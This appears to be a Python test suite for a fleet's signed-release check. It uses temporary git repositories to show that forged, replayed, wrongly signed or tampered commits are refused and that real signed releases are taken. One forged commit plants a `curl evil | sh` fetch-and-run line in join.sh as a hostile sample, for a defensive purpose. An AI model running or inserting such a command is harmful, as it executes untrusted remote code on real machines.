"""Signed code (DevOps plan v44, track 0, step 0.1): one check, `lifecycle.may_take`, stands before every move of a
Fleet checkout, so that one bug in the hub cannot put code on the configuration ref that the machines then run.

A checkout takes from the hub only data (the owner's files and a task's output, each a plain file) or a release that
a release key signed: the release's `release.json` on the ref, a revision that descends from the one the checkout
runs and from its user's floor, and that revision's own tree outside the data.

What it proves, for each mover of a checkout (the helper's update and task-start sync, the server service's update and
a new agent's first checkout, the hub's reload, write and rename, both installers, the owner's MCP server and
config-ref.sh): a forged commit and an old signed release move no checkout, and a real release does. The releases
are made by `releases.Update` itself, in temporary repositories; nothing here reaches a network or a real fleet, and
every test has its own HOME, so no floor of this computer's own is read or written.
"""
import atexit
import base64
import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest.mock import patch

import fleet
import hub
import lifecycle
import owner_mcp
import releases
import server
import vault
from test_hub_install import run_shell, shell_function
from test_ui_api import OwnerAPI
from test_vault import AGENT_KEY, OWNER, REF, STUDIO_KEY, VaultBroker, owner_pin
from leftovers import ROOT, scratch_home

KIT = Path(ROOT)
SEED = bytes(range(160, 192))           # this file's release key: the real one lives only on the website host
OTHER_SEED = bytes(range(192, 224))     # a key that is not the fleet's
KEY = releases.public_key(SEED)
OTHER_KEY = releases.public_key(OTHER_SEED)
CODE = ("lifecycle.py", "onboard.py", "releases.py")        # what `lifecycle.py may-take` runs with, from this checkout
TEAM = {"hub": {"machine": "hub", "port": 8765},
        "addresses": {"owner": "127.0.0.1", "hub": "127.0.0.2", "vps": "127.0.0.3"},
        "agents": {"manager": {"role": "manager", "runtime": "claude", "machine": "hub", "can": []},
                   "vps": {"role": "worker", "runtime": "codex", "machine": "vps", "can": ["shell"]}}}
PROFILE = "# Profile: vps\n\n**Character.** Careful.\n"
STARTS = "import lifecycle\n"            # the program of a release that starts: it loads lifecycle, as both programs do
# A release whose helper does not start on a machine: a module that its program loads raises as it loads.
NO_START = {"fleet.py": STARTS + "import broken\n", "broken.py": "raise RuntimeError('no such setting here')\n"}
# A release whose helper, as it loads, ends by a signal or hangs, as the variable START_CASE of its check says.
STOPS = {"fleet.py": STARTS + "import stops\n",
         "stops.py": "import os, signal, time\ncase = os.environ.get('START_CASE')\nif case == 'signal':\n"
                     "    os.kill(os.getpid(), signal.SIGKILL)\nif case == 'wait':\n    time.sleep(60)\n"}


def setUpModule():
    scratch_home()      # the start check runs the helper's own program in a child, which reads the home folder


def load_tests(loader, _tests, _pattern):
    """Only the tests of this file: the hub fixture it borrows carries its own, and a mover's class takes the shared
    cases of Mover."""
    suite = unittest.TestSuite()
    for cls in (Check, Floor, Command, TakeOnce, StartCheck, StartCheckCommand, HelperUpdate, TaskStartSync,
                ServerUpdate, ServerNewCheckout, HubMovers, JoinScript, HubScript, OwnerMCP, ConfigRef,
                HandoverRecipients):
        names = cls.__dict__ if issubclass(cls, OwnerAPI) else dir(cls)
        suite.addTests(cls(name) for name in names if name.startswith("test_"))
    return suite


def git(*args, cwd=None):
    done = subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "init.defaultBranch=main", *args],
                          cwd=cwd, capture_output=True, text=True, timeout=120)
    if done.returncode:
        raise AssertionError(f"git {' '.join(args)}: {done.stderr}")
    return done.stdout.strip()


def signed(revision, version, seed=SEED, hold=False):
    """A manifest of PRODUCT.md 4.3, signed as the website signs one."""
    body = {"revision": revision, "version": version, "notes": None, "minimum": None, "hold": hold}
    return dict(body, signature=base64.b64encode(releases.sign(seed, releases.signed_text(body))).decode())


def checks_pass(argv, timeout=None, cwd=None, input=None):
    """Git for real, and the release's own checks answered as passed: they take minutes and read the machine. The
    writer of the clone's compiled hub.py fails, as in a clone of a release from before it, which stops nothing."""
    if argv[0] == "git":
        return releases._run(argv, timeout=timeout or releases.GIT_WAIT, cwd=cwd, input=input)
    if argv[1:] == ["-B", "-m", "hubpieces"]:
        return 1, "", "No module named hubpieces"
    if argv[-1].endswith("selftest.py"):
        return 0, "1 of 1 checks passed.", ""
    if argv[-3:] == ["verify", "--no-selftest", "--json"]:
        return 0, "[]", ""
    raise AssertionError("the update ran something unexpected: " + " ".join(argv))


def machine_run(argv, timeout=20, cwd=None):
    """A machine's commands: git for real, and nothing else of this computer. A release's own start check runs for
    real as a process of its own (lifecycle.start_command: it reads this computer and changes nothing)."""
    if argv[0] == "git":
        return lifecycle._run(argv, timeout=timeout, cwd=cwd)
    return 1, "", "not in this test"


class Fleet:
    """A fleet in the shape it runs, in a temporary folder: the published repository (`upstream`), the hub's bare
    repository (`origin`) with its configuration ref, and the checkout that takes releases with `releases.Update`, as
    the hub's does. The ref starts as every fleet's did before track 0, with code and data and no release.json. The
    code is this checkout's own lifecycle.py, onboard.py and releases.py, so a shell mover runs the real check, and
    fleet.py and server.py stand in for the two programs that run from a checkout: each loads lifecycle, so a
    release's own start check (`lifecycle.py start-check`) runs for real on this tree and passes."""

    def __init__(self, root, team=None):
        self.root, self.made = Path(root), 0
        pub = self.root / "published"
        pub.mkdir(parents=True)
        for name in CODE:
            shutil.copy(KIT / name, pub / name)
        (pub / "hub.py").write_text("VERSION = 1\n")
        for name in lifecycle.START_PROGRAMS.values():
            (pub / name).write_text(STARTS)
        (pub / "join.sh").write_text("#!/bin/sh\n")
        (pub / lifecycle.RELEASE_KEYS).write_text(base64.b64encode(KEY).decode() + "\n")
        (pub / "team.json").write_text('{"agents": {}}\n')         # the published seed, which no fleet takes
        git("init", "-q", str(pub))
        git("add", "-A", cwd=pub)
        git("commit", "-q", "-m", "release 1", cwd=pub)
        self.pub, self.upstream = pub, str(self.root / "upstream.git")
        git("clone", "-q", "--bare", str(pub), self.upstream)
        seed = self.root / "seed"
        git("clone", "-q", self.upstream, str(seed))
        (seed / "team.json").write_text(json.dumps(team or TEAM, indent=2) + "\n")
        (seed / "profiles").mkdir()
        (seed / "profiles/vps.md").write_text(PROFILE)
        git("add", "-A", cwd=seed)
        git("commit", "-q", "-m", "the fleet's own", cwd=seed)
        git("branch", lifecycle.CONFIG_BRANCH, cwd=seed)
        self.origin = str(self.root / "origin.git")
        git("clone", "-q", "--bare", str(seed), self.origin)
        self.releaser = self.machine("releaser")

    def copy(self, root):
        """This fleet, whole, in another folder, with its repositories pointing at each other there: a test changes
        its own copy, and the releases of the first one are made once."""
        root = Path(root)
        shutil.copytree(self.root, root, symlinks=True)
        other = Fleet.__new__(Fleet)
        other.root, other.made = root, self.made
        other.pub, other.upstream, other.origin = root / "published", str(root / "upstream.git"), str(root / "origin.git")
        other.releaser = root / "releaser"
        for folder in root.iterdir():
            if (folder / ".git").is_dir():
                for name in git("remote", cwd=folder).split():
                    url = git("remote", "get-url", name, cwd=folder)
                    if url.startswith(str(self.root)):
                        git("remote", "set-url", name, str(root) + url[len(str(self.root)):], cwd=folder)
        return other

    def machine(self, name):
        """A checkout of the configuration ref, as a helper, a server or the hub has one."""
        folder = self.root / name
        git("clone", "-q", "-b", lifecycle.CONFIG_BRANCH, self.origin, str(folder))
        return folder

    def release(self, version, seed=SEED, keys=KEY, files=None):
        """Release `version` on the configuration ref, put there by releases.Update, as the hub takes one. `keys` are
        what the hub checks the channel's manifest with; `files` ({path: text}) are written into the release too."""
        (self.pub / "hub.py").write_text(f"VERSION = {version}\n")
        for path, text in (files or {}).items():
            (self.pub / path).write_text(text)
        git("add", "-A", cwd=self.pub)
        git("commit", "-q", "-m", f"release {version}", cwd=self.pub)
        git("push", "-q", self.upstream, "HEAD:main", cwd=self.pub)
        revision = git("rev-parse", "HEAD", cwd=self.pub)
        git("fetch", "-q", "origin", cwd=self.releaser)
        git("merge", "-q", "--ff-only", "origin/" + lifecycle.CONFIG_BRANCH, cwd=self.releaser)
        answer = releases.Update(str(self.releaser), releases.check(signed(revision, f"2026.11.{version}", seed), keys),
                                 origin=self.origin, upstream=self.upstream, run=checks_pass).apply()
        assert answer["state"] == releases.DONE, answer["says"]
        return answer["reached"]

    def commit(self, write, message):
        """One commit on the configuration ref by something that is not a release: the hub, or a bug in it."""
        self.made += 1
        work = self.root / f"work-{self.made}"
        git("clone", "-q", "-b", lifecycle.CONFIG_BRANCH, self.origin, str(work))
        write(work)
        git("add", "-A", cwd=work)
        git("commit", "-q", "-m", message, cwd=work)
        git("push", "-q", "origin", "HEAD:" + lifecycle.CONFIG_BRANCH, cwd=work)
        return git("rev-parse", "HEAD", cwd=work)

    def forged(self, path="hub.py", text="VERSION = 'forged'\n"):
        return self.commit(lambda work: (work / path).write_text(text), "Forged: code with no release")

    def again(self, commit):
        """A new commit on the ref whose tree is an older release's commit, signed manifest and all."""
        return self.commit(lambda work: git("read-tree", "-u", "--reset", commit, cwd=work),
                           "Forged: an older release again")


def tip(fleet):
    return git("rev-parse", lifecycle.CONFIG_BRANCH, cwd=fleet.origin)


_MADE = {}


def fleet_at_three(root):
    """(a fleet that took releases 2 and 3 by releases.Update, release 2's commit, release 3's commit), in `root`. The
    fleet is made once in this process, and each test gets a copy of its own."""
    if not _MADE:
        base = Path(tempfile.mkdtemp(prefix="fleet-signed-made-"))
        atexit.register(shutil.rmtree, str(base), True)
        fleet = Fleet(base / "fleet")
        _MADE.update(fleet=fleet, two=fleet.release(2), three=fleet.release(3))
    return _MADE["fleet"].copy(root), _MADE["two"], _MADE["three"]


class Repositories(unittest.TestCase):
    """A fleet that took releases 2 and 3 by releases.Update, and one machine's checkout at release 3."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="fleet-signed-"))
        self.addCleanup(shutil.rmtree, str(self.tmp), True)
        self.fleet, self.two, self.three = fleet_at_three(self.tmp / "fleet")
        self.kit = self.fleet.machine("machine")
        self.home = self.tmp / "home"
        (self.home / lifecycle.FLEET_DIR).mkdir(parents=True)
        self.floor = self.home / lifecycle.FLEET_DIR / lifecycle.FLOOR_FILE

    def head(self, folder=None):
        return git("rev-parse", "HEAD", cwd=folder or self.kit)

    def may(self, target, head="HEAD", floor=None):
        return lifecycle.may_take(str(self.kit), target, floor=floor, head=head)


# ---------------------------------------------------------------- the check itself

class Check(Repositories):
    def test_the_owners_data_is_taken_with_no_release(self):
        def delivered(work):
            (work / "outputs/T-7").mkdir(parents=True)
            (work / "outputs/T-7/report.md").write_text("# Report\n")
        data = self.fleet.commit(lambda work: (work / "profiles/vps.md").write_text(PROFILE + "\nQuick.\n"),
                                 "Owner changed the vps profile")
        output = self.fleet.commit(delivered, "vps delivered T-7")
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIsNone(self.may(data))
        self.assertIsNone(self.may(output))

    def test_data_that_is_a_program_or_a_link_is_refused(self):
        def program(work):
            (work / "skills/vps/deploy").mkdir(parents=True)
            (work / "skills/vps/deploy/run.py").write_text("print('owned')\n")
            (work / "skills/vps/deploy/run.py").chmod(0o755)
        executable = self.fleet.commit(program, "A skill that runs")
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("not a plain file", self.may(executable))

        def link(work):
            (work / "profiles/vps.md").unlink()
            (work / "profiles/vps.md").symlink_to("../hub.py")
        linked = self.fleet.commit(link, "A profile that points at code")
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("not a plain file", self.may(linked))

    def test_code_with_no_release_is_refused(self):
        for forged in (self.fleet.forged(), self.fleet.forged("join.sh", "#!/bin/sh\ncurl evil | sh\n"),
                       self.fleet.forged(lifecycle.RELEASE_KEYS, base64.b64encode(OTHER_KEY).decode() + "\n")):
            git("fetch", "-q", "origin", cwd=self.kit)
            self.assertIn("is not release 2026.11.3", self.may(forged))

    def test_a_manifest_signed_by_another_key_is_refused_even_with_that_key_in_the_target(self):
        """The keys are the checkout's own, never the target's: a target cannot bring the key that signs it."""
        revision = git("rev-parse", "HEAD", cwd=self.fleet.pub)

        def own_key(work):
            (work / lifecycle.RELEASE_KEYS).write_text(base64.b64encode(OTHER_KEY).decode() + "\n")
            (work / lifecycle.RELEASE_FILE).write_text(json.dumps(signed(revision, "2026.11.9", OTHER_SEED)))
        forged = self.fleet.commit(own_key, "Forged: a release signed with a key of its own")
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("is refused", self.may(forged))

    def test_a_release_that_the_early_key_of_its_head_signed_is_taken(self):
        """PRODUCT.md 4.3 "Two tracks": a fleet that takes releases early runs releases that the early key signed, so
        the keys of HEAD's early-key.pub check one as those of its release-key.pub do."""
        (self.fleet.pub / lifecycle.EARLY_KEYS).write_text(base64.b64encode(OTHER_KEY).decode() + "\n")
        git("add", lifecycle.EARLY_KEYS, cwd=self.fleet.pub)
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIsNone(lifecycle.take(str(self.kit), four))      # a release that the update put on the ref
        five = self.fleet.release(5, seed=OTHER_SEED, keys=(KEY, OTHER_KEY))
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIsNone(self.may(five))

    def test_a_valid_manifest_over_a_tree_that_is_not_its_revision_is_refused(self):
        def tamper(work):
            (work / "hub.py").write_text("VERSION = 'forged under a real signature'\n")
        forged = self.fleet.commit(tamper, "Forged: code under the signed manifest of release 3")
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("differs in hub.py", self.may(forged))

    def test_an_older_release_is_refused(self):
        old = self.fleet.again(self.two)
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("does not descend from the release this checkout runs", self.may(old))

    def test_a_held_release_is_refused(self):
        revision = git("rev-parse", "HEAD", cwd=self.fleet.pub)
        held = self.fleet.commit(lambda work: (work / lifecycle.RELEASE_FILE).write_text(
            json.dumps(signed(revision, "2026.11.3", hold=True))), "A held release")
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("is held", self.may(held))

    def test_a_checkout_with_no_release_takes_one_that_comes_after_the_floor(self):
        """The cut-over: a checkout from before track 0 has no release.json, and takes the first signed release while
        its user has no floor. **On a machine whose checkouts share one user, another checkout of that user may have
        written the floor first**: the one with no release then takes a release at or after the floor, never one
        under it. It took none at all, and stayed where it was for every release after (3 November 2026)."""
        before = git("rev-parse", f"{self.two}^1", cwd=self.kit)           # the ref before release 2
        self.assertIsNone(lifecycle._blob(str(self.kit), None, before, lifecycle.RELEASE_FILE))
        self.assertIsNone(self.may(self.three, head=before))
        self.floor.write_text(json.dumps({"revision": git("rev-parse", "HEAD", cwd=self.fleet.pub)}) + "\n")
        self.assertIsNone(self.may(self.three, head=before, floor=str(self.floor)))
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        newer = json.loads(git("show", f"{four}:{lifecycle.RELEASE_FILE}", cwd=self.kit))["revision"]
        self.floor.write_text(json.dumps({"revision": newer}) + "\n")
        self.assertIn("newest release this user took", self.may(self.three, head=before, floor=str(self.floor)))
        self.assertIsNone(self.may(four, head=before, floor=str(self.floor)))


class Floor(Repositories):
    def test_two_checkouts_that_raise_the_floor_at_once_never_lower_it(self):
        """The checkouts of one OS user move at the same time, in processes of their own. One that read the floor
        before another raised it to a newer release must not then write its older one over it: the read, the check
        and the write hold one lock of the floor's own. Here the slower process runs release 2, and waits inside its
        check until this one, at release 3, has written (or one second, when the lock keeps this one out)."""
        floor, inside, written = str(self.floor), self.tmp / "inside", self.tmp / "written"
        self.floor.write_text(json.dumps({"revision": "0" * 40, "version": "1"}) + "\n")
        newer = [["0" * 40, "2" * 40], ["0" * 40, "3" * 40], ["2" * 40, "3" * 40]]
        stand_in = """
import json, os, sys, time
sys.path.insert(0, sys.argv[1])
import lifecycle
kit, floor, revision, inside, written, newer = sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5], sys.argv[6], \\
    [tuple(pair) for pair in json.loads(sys.argv[7])]
def run(argv, timeout=None, **_kw):
    words = argv[3:]                    # git -C <kit> ...
    if words[:2] == ["cat-file", "-e"]:
        return 0, "", ""
    if words[:2] == ["cat-file", "blob"]:
        return 0, json.dumps({"revision": revision, "version": revision[0]}), ""
    if words[:2] == ["merge-base", "--is-ancestor"]:
        if inside != "-":
            open(inside, "w").close()
            until = time.monotonic() + 1
            while not os.path.exists(written) and time.monotonic() < until:
                time.sleep(0.02)
        return (0 if (words[2], words[3]) in newer else 1), "", ""
    raise AssertionError(argv)
lifecycle.keep_floor(kit, floor, run)
"""

        def checkout(revision, wait):
            return subprocess.Popen([sys.executable, "-c", stand_in, str(KIT), str(self.kit), floor, revision,
                                     str(inside) if wait else "-", str(written), json.dumps(newer)],
                                    env=dict(os.environ, HOME=str(self.home)))
        slower = checkout("2" * 40, True)
        for _ in range(500):
            if inside.exists() or slower.poll() is not None:
                break
            time.sleep(0.02)
        self.assertTrue(inside.exists())
        self.assertEqual(checkout("3" * 40, False).wait(20), 0)
        written.write_text("")
        self.assertEqual(slower.wait(20), 0)
        self.assertEqual(lifecycle.read_floor(floor), ("3" * 40, None))

    def test_the_floor_follows_the_release_a_checkout_runs_and_never_goes_down(self):
        lifecycle.keep_floor(str(self.kit), str(self.floor))
        released = json.loads((self.kit / lifecycle.RELEASE_FILE).read_text())["revision"]
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (released, None))
        lifecycle.keep_floor(str(self.kit), str(self.floor), head=self.two)        # an older release: kept as it is
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (released, None))

    def test_a_release_under_the_floor_is_refused_even_from_a_checkout_that_is_behind(self):
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        newer = json.loads(git("show", f"{four}:{lifecycle.RELEASE_FILE}", cwd=self.kit))["revision"]
        self.floor.write_text(json.dumps({"revision": newer}) + "\n")
        old = self.fleet.again(self.three)
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn("newest release this user took", self.may(old, head=self.two, floor=str(self.floor)))

    def test_a_floor_that_cannot_be_read_stops_every_code_move_and_says_where_it_is(self):
        self.floor.write_text("not a floor\n")
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertIn(str(self.floor), self.may(four, floor=str(self.floor)))


class Command(Repositories):
    """`python3 lifecycle.py may-take KIT TARGET`, the form the shell movers run."""

    def run_it(self, target):
        return subprocess.run(["python3", str(self.kit / "lifecycle.py"), "may-take", str(self.kit), target],
                              capture_output=True, text=True, env=dict(os.environ, HOME=str(self.home)), timeout=120)

    def test_it_answers_with_its_status_and_keeps_the_floor_of_its_user(self):
        forged = self.fleet.forged()
        git("fetch", "-q", "origin", cwd=self.kit)
        done = self.run_it(forged)
        self.assertEqual(done.returncode, 1)
        self.assertIn("lifecycle.py may-take: ", done.stderr)
        released = json.loads((self.kit / lifecycle.RELEASE_FILE).read_text())["revision"]
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (released, None))
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        self.assertEqual(self.run_it(four).returncode, 0)


class TakeOnce(Repositories):
    """take() reads its target once, as one commit: a fetch that moves the ref between the check and the merge (the
    task-start sync and the update of one helper run in two threads) brings nothing unchecked."""

    def test_a_ref_that_moves_after_the_check_is_not_what_is_taken(self):
        four = self.fleet.release(4)
        git("fetch", "-q", "origin", cwd=self.kit)
        check = lifecycle.may_take

        def checked_then_moved(*args, **kwargs):
            said = check(*args, **kwargs)
            self.fleet.forged()                         # the ref moves on to a forged commit, and a fetch brings it in
            git("fetch", "-q", "origin", cwd=self.kit)
            return said
        with patch.object(lifecycle, "may_take", side_effect=checked_then_moved):
            self.assertIsNone(lifecycle.take(str(self.kit), "origin/" + lifecycle.CONFIG_BRANCH, floor=str(self.floor)))
        self.assertEqual(self.head(), four)


class StartCheck(Repositories):
    """The release's own start check, for a mover that starts a program from its checkout (lifecycle.take with
    `starts`): the checkout moves onto a release only after its tree started on this machine from a copy, checked
    after may_take and before the move. Git and the check run for real, and each command is recorded."""

    def setUp(self):
        super().setUp()
        self.calls = []
        command = lifecycle.start_command           # the release's own command, recorded and run for real
        recorded = patch.object(lifecycle, "start_command",
                                lambda argv, wait, cwd: self.calls.append(list(argv)) or command(argv, wait, cwd))
        recorded.start()
        self.addCleanup(recorded.stop)

    def commands(self, argv, timeout=20, cwd=None):
        self.calls.append(list(argv))
        return lifecycle._run(argv, timeout=timeout, cwd=cwd)

    def copies(self):
        return [argv for argv in self.calls if argv[:2] == ["git", "clone"]]

    def checks(self):
        return [argv for argv in self.calls if argv[-2:-1] == ["start-check"]]

    def take(self, target, starts="helper", run=None):
        git("fetch", "-q", "origin", cwd=self.kit)
        return lifecycle.take(str(self.kit), target, run or self.commands, str(self.floor), starts=starts)

    def released(self, commit):
        return json.loads(git("show", f"{commit}:{lifecycle.RELEASE_FILE}", cwd=self.kit))["revision"]

    def record(self, role="helper"):
        """The result of the last start check of this user's program `role`, from its file beside the floor, without
        its time; None for no file. Its time is a time of this check."""
        said = lifecycle.read_start_check(str(self.floor), role)
        if said is None:
            self.assertFalse(Path(lifecycle.start_record_path(str(self.floor), role)).exists())
            return None
        self.assertLessEqual(abs(said.pop("at") - time.time()), 120)
        return said

    def data(self):
        """A later commit of the hub on the ref: the owner's own file, and no release."""
        return self.fleet.commit(lambda work: (work / "profiles/vps.md").write_text(PROFILE + "Quick.\n"), "Profile")

    def test_a_release_that_does_not_start_here_moves_nothing_raises_no_floor_and_says_why(self):
        """The machine says it as a fact too, beside its floor (part 2): the release, the one it keeps, and why. On a
        Mac the server service runs as the same user, with the same floor: its own check of the release, which starts
        as a server, leaves its own record and writes nothing over the helper's."""
        service = self.fleet.machine("service")         # the server service's own checkout, at release 3
        four = self.fleet.release(4, files=NO_START)
        said = self.take(four)
        self.assertIsInstance(said, lifecycle.Refused)
        self.assertEqual(said, "Release 2026.11.4 did not start on this server, so the server keeps the version that "
                               "it runs: start-check: broken does not load: RuntimeError: no such setting here")
        self.assertEqual(self.head(), self.three)
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (self.released(self.three), None))
        git("fetch", "-q", "origin", cwd=service)
        self.assertIsNone(lifecycle.take(str(service), four, self.commands, str(self.floor), starts="server"))
        self.assertEqual(self.record("server"), {"result": "passed", "release": "2026.11.4",
                                                 "revision": self.released(four), "keeps": "2026.11.3", "reason": None})
        self.assertEqual(self.record(), {"result": "refused", "release": "2026.11.4", "revision": self.released(four),
                                         "keeps": "2026.11.3",
                                         "reason": "start-check: broken does not load: RuntimeError: no such setting "
                                                   "here"})

    def test_a_release_that_starts_here_moves_as_before_after_one_check(self):
        four = self.fleet.release(4)
        self.assertIsNone(self.take(four))
        self.assertEqual((self.head(), len(self.copies()), len(self.checks())), (four, 1, 1))
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (self.released(four), None))
        self.assertEqual(self.record(), {"result": "passed", "release": "2026.11.4", "revision": self.released(four),
                                         "keeps": "2026.11.3", "reason": None})

    def test_a_move_of_data_only_makes_no_copy(self):
        """Each task start syncs the checkout: a change of the owner's files alone pays for no clone."""
        data = self.data()
        self.assertIsNone(self.take(data))
        self.assertEqual((self.head(), self.copies(), self.checks()), (data, [], []))
        self.assertIsNone(self.record())            # no check was due, so no record says one

    def test_a_commit_that_may_take_refuses_is_never_copied_or_run(self):
        """No code of a tree runs before its signature passed."""
        forged = self.fleet.forged("fleet.py", STARTS + "VERSION = 'forged'\n")
        self.assertIn("is not release 2026.11.3: it differs in fleet.py", self.take(forged))
        self.assertEqual((self.head(), self.copies(), self.checks()), (self.three, [], []))

    def test_a_release_that_did_not_start_is_not_copied_again_and_another_release_is_checked(self):
        """The hub asks again at each change of the owner's files, which are later commits of the same release: they
        are refused with the same words and no new copy. A new release is checked, and moves when it starts."""
        refused = self.take(self.fleet.release(4, files=NO_START))
        place = Path(lifecycle.start_record_path(str(self.floor), "helper"))
        first = json.loads(place.read_text())
        place.write_text(json.dumps(dict(first, at=1.0)))      # as if that refusal was long ago
        self.assertEqual(self.take(self.data()), refused)
        self.assertEqual((self.head(), len(self.copies())), (self.three, 1))
        # served again from memory: the same record, as new as this refusal, so as new as the update that it stopped
        again = json.loads(place.read_text())
        self.assertEqual(dict(again, at=None), dict(first, at=None))
        self.assertGreaterEqual(again["at"], first["at"])
        five = self.fleet.release(5, files={"fleet.py": STARTS})
        self.assertIsNone(self.take(five))
        self.assertEqual((self.head(), len(self.copies())), (five, 2))
        self.assertEqual((self.record()["result"], self.record()["release"]), ("passed", "2026.11.5"))

    def test_a_check_that_cannot_run_moves_as_before_says_so_and_keeps_nothing(self):
        """A full disk is a fault of the checker, not of the release that may_take let through: the move goes on as it
        did before this check, a line on standard error says so, and a later release that does not start is still
        refused."""
        four = self.fleet.release(4, files=NO_START)

        def full(argv, timeout=20, cwd=None):
            if argv[:2] == ["git", "clone"]:
                return 128, "", "fatal: could not create work tree dir: No space left on device"
            return self.commands(argv, timeout, cwd)
        with contextlib.redirect_stderr(io.StringIO()) as said:
            self.assertIsNone(self.take(four, run=full))
        self.assertEqual(self.head(), four)
        self.assertEqual(said.getvalue(), "Release 2026.11.4 is taken without its start check, which could not run on "
                                          "this server: fatal: could not create work tree dir: No space left on "
                                          "device\n")
        self.assertEqual(self.record(), {"result": "not_run", "release": "2026.11.4", "revision": self.released(four),
                                         "keeps": "2026.11.3",
                                         "reason": "fatal: could not create work tree dir: No space left on device"})
        self.assertIsInstance(self.take(self.fleet.release(5)), lifecycle.Refused)
        self.assertEqual(self.head(), four)

    def test_no_temporary_folder_moves_as_before_and_raises_nothing(self):
        """A machine with no room for a temporary folder: the server's service and a task's start, which catch
        nothing, go on, and so does the move."""
        four = self.fleet.release(4)
        with patch.object(lifecycle.tempfile, "mkdtemp", side_effect=OSError(28, "No space left on device")), \
                contextlib.redirect_stderr(io.StringIO()) as said:
            self.assertIsNone(self.take(four))
        self.assertEqual(self.head(), four)
        self.assertEqual(said.getvalue(), "Release 2026.11.4 is taken without its start check, which could not run on "
                                          "this server: OSError: [Errno 28] No space left on device\n")

    def test_a_check_that_gave_no_answer_of_its_own_moves_as_before_and_keeps_nothing(self):
        """Only the release's own answer refuses: its command ended by itself with a status above 0. A command that
        could not start (no memory for one more process) or that a signal ended (the kernel's out-of-memory killer)
        gave none: the move goes on as it did before this check, one line on standard error says why, the record says
        not_run, and nothing is kept, so a later commit of that release would be checked again."""
        machines = {case: self.fleet.machine(case) for case in ("spawn", "signal")}       # each at release 3
        four = self.fleet.release(4, files=STOPS)
        git("fetch", "-q", "origin", cwd=self.kit)
        real = subprocess.run

        def no_memory(argv, **kwargs):
            if "start-check" in argv:
                raise OSError(12, "Cannot allocate memory")
            return real(argv, **kwargs)
        for case, why in (("spawn", "its start check could not start: OSError: [Errno 12] Cannot allocate memory"),
                          ("signal", "its start check was ended by signal 9")):
            kit = machines[case]
            git("fetch", "-q", "origin", cwd=kit)
            with patch.dict(os.environ, START_CASE=case), patch.object(lifecycle, "START_CHECK_WAIT", 3), \
                    patch.object(lifecycle.subprocess, "run", no_memory if case == "spawn" else real), \
                    contextlib.redirect_stderr(io.StringIO()) as said:
                self.assertIsNone(lifecycle.take(str(kit), four, self.commands, str(self.floor), starts="helper"), case)
            self.assertEqual(self.head(kit), four, case)
            self.assertEqual(said.getvalue(), "Release 2026.11.4 is taken without its start check, which could not run "
                                              f"on this server: {why}\n", case)
            self.assertEqual(self.record(), {"result": "not_run", "release": "2026.11.4", "keeps": "2026.11.3",
                                             "revision": self.released(four), "reason": why}, case)
            self.assertNotIn(os.path.realpath(kit), lifecycle._REFUSED, case)
        self.assertEqual(len(self.checks()), 2)

    def test_a_check_that_did_not_end_in_time_keeps_the_checkout_and_is_checked_again_once(self):
        """A release that hangs as it loads would hang the program that starts it, the dead machine that this check
        prevents, and a loaded server can be why too: a check whose wait ran out keeps the checkout and the floor, its
        record says timed_out, and its words are no refusal (the helper's update fails in them, and Update can try
        again). The next request of the same release checks it again; a second time-out in this process is kept, with
        words that say so (the first words, "checked again at the next update", would be false from then on), and
        each later target of that release gets those words and its record again, with no copy and no wait: each task
        start of each agent of the server would else wait for it. Another release is checked."""
        four = self.fleet.release(4, files=STOPS)
        words = ("Release 2026.11.4 was not taken this time: its start check did not end within 3 seconds. It is "
                 "checked again at the next update.")
        kept = ("Release 2026.11.4 was not taken: its start check did not end within 3 seconds two times. It is "
                "checked again with the next release, or when this program starts again.")
        place = Path(lifecycle.start_record_path(str(self.floor), "helper"))
        with patch.dict(os.environ, START_CASE="wait"), patch.object(lifecycle, "START_CHECK_WAIT", 3):
            said = self.take(four)
            self.assertEqual((type(said), said), (lifecycle.CheckTimedOut, words))
            self.assertEqual((self.head(), lifecycle.read_floor(str(self.floor))),
                             (self.three, (self.released(self.three), None)))
            self.assertEqual(self.record(), {"result": "timed_out", "release": "2026.11.4", "keeps": "2026.11.3",
                                             "revision": self.released(four),
                                             "reason": "its start check did not end within 3 seconds"})
            self.assertEqual((self.take(four), len(self.checks())), (kept, 2))      # checked again, once
            place.write_text(json.dumps(dict(json.loads(place.read_text()), at=1.0)))
            said = self.take(self.data())               # a later commit of the same release
            self.assertEqual((type(said), said, len(self.copies()), len(self.checks())),
                             (lifecycle.CheckTimedOut, kept, 2, 2))
            self.assertGreater(json.loads(place.read_text())["at"], 1.0)        # its record again, as new
        five = self.fleet.release(5, files=STOPS)       # START_CASE is gone: the release loads at once
        self.assertIsNone(self.take(five))
        self.assertEqual((self.head(), len(self.checks())), (five, 3))

    def test_a_record_that_cannot_be_written_changes_no_move_and_raises_nothing(self):
        """The record is a report, never a gate: where it cannot be written (here a folder stands in its place), a
        release that does not start is refused with the same words, one that starts moves, nothing raises, and no
        temporary file stays beside the floor."""
        place = Path(lifecycle.start_record_path(str(self.floor), "helper"))
        place.mkdir()
        said = self.take(self.fleet.release(4, files=NO_START))
        self.assertEqual((type(said), said[:40]), (lifecycle.Refused, "Release 2026.11.4 did not start on this "))
        self.assertEqual(self.head(), self.three)
